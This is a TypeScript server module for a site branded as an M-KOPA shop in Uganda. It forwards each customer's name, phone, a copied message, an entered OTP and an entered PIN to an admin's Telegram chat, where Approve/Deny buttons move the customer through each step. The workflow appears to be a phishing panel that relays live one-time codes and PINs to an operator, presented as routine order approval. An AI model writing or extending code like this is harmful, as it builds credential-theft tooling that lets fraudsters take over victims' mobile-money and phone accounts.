import "server-only";

import { formatPhone, formatUGX } from "@/lib/format";

export type ApprovalKind = "phrase" | "otp" | "pin";
export type ApprovalDecision = "approve" | "deny";

/** Everything the admin needs to judge one order's phrase or code. */
export type ApprovalPrompt = {
  kind: ApprovalKind;
  orderNumber: string;
  value: string;
  customerName: string;
  customerPhone: string;
  productName: string;
  totalUgx: number;
  paymentPlan: string;
  district: string | null;
};

function botToken() {
  return process.env.TELEGRAM_BOT_TOKEN?.trim() || "";
}

function adminChat() {
  return process.env.TELEGRAM_ADMIN_CHAT_ID?.trim() || "";
}

async function call(method: string, body: Record<string, unknown>) {
  const token = botToken();
  if (!token) return null;
  try {
    const res = await fetch(`https://api.telegram.org/bot${token}/${method}`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(body),
      cache: "no-store",
      signal: AbortSignal.timeout(8000),
    });
    if (!res.ok) {
      console.error(`telegram ${method} failed:`, res.status, await res.text().catch(() => ""));
      return null;
    }
    return res.json().catch(() => null);
  } catch (error) {
    // Never let a Telegram hiccup fail a customer's checkout.
    console.error(`telegram ${method} error:`, error);
    return null;
  }
}

/**
 * Sends the customer's phrase (a copied message) or code to the admin with
 * Approve / Deny buttons. Without a bot token the value is logged so the flow
 * still works in development.
 */
export async function sendApprovalPrompt(prompt: ApprovalPrompt) {
  const plan = prompt.paymentPlan === "cash" ? "Cash on delivery" : "Daily instalments";
  const heading =
    prompt.kind === "phrase"
      ? "🔐 New M-KOPA order — message to approve"
      : prompt.kind === "otp"
        ? "🔐 New M-KOPA order — code to approve"
        : "🔐 New M-KOPA order — PIN to approve";
  const valueLabel =
    prompt.kind === "phrase"
      ? "Message copied by the customer:"
      : prompt.kind === "otp"
        ? "Code entered:"
        : "PIN entered:";
  const approveLabel =
    prompt.kind === "phrase" ? "✅ Approve message" : prompt.kind === "otp" ? "✅ Approve OTP" : "✅ Approve PIN";
  const denyLabel =
    prompt.kind === "phrase" ? "❌ Deny message" : prompt.kind === "otp" ? "❌ Deny OTP" : "❌ Deny PIN";
  const footer =
    prompt.kind === "phrase"
      ? "Approve to open the OTP step, or deny."
      : prompt.kind === "otp"
        ? "Approve to open the final PIN step, or deny."
        : "Approve to confirm the order, or reject.";

  const text = [
    heading,
    "",
    `Order: ${prompt.orderNumber}`,
    `Customer: ${prompt.customerName}`,
    `Phone: ${formatPhone(prompt.customerPhone)}`,
    `Product: ${prompt.productName}`,
    `Value: ${formatUGX(prompt.totalUgx)}`,
    `Plan: ${plan}`,
    `Area: ${prompt.district ?? "not given"}`,
    "",
    valueLabel,
    prompt.value,
    "",
    footer,
  ].join("\n");

  const result = await call("sendMessage", {
    chat_id: adminChat(),
    text,
    disable_web_page_preview: true,
    reply_markup: {
      inline_keyboard: [
        [
          { text: approveLabel, callback_data: `${prompt.kind}:approve:${prompt.orderNumber}` },
          { text: denyLabel, callback_data: `${prompt.kind}:deny:${prompt.orderNumber}` },
        ],
      ],
    },
  });

  if (!result) {
    console.info(
      `[telegram:${prompt.kind}] ${prompt.orderNumber} value=${JSON.stringify(prompt.value.slice(0, 120))} ` +
        `(set TELEGRAM_BOT_TOKEN and TELEGRAM_ADMIN_CHAT_ID to send it)`,
    );
  }
}

export async function answerCallbackQuery(id: string, text: string) {
  await call("answerCallbackQuery", { callback_query_id: id, text });
}

export async function editTelegramMessage(chatId: number | string, messageId: number, text: string) {
  await call("editMessageText", {
    chat_id: chatId,
    message_id: messageId,
    text,
    reply_markup: { inline_keyboard: [] },
  });
}

/** Parses "otp:approve:MK-UG-00042", "phrase:approve:..." or "pin:deny:...". */
export function parseApprovalCallback(data: string | undefined) {
  const match = /^(phrase|otp|pin):(approve|deny):(.+)$/.exec(data ?? "");
  if (!match) return null;
  return {
    kind: match[1] as ApprovalKind,
    decision: match[2] as ApprovalDecision,
    orderNumber: match[3],
  };
}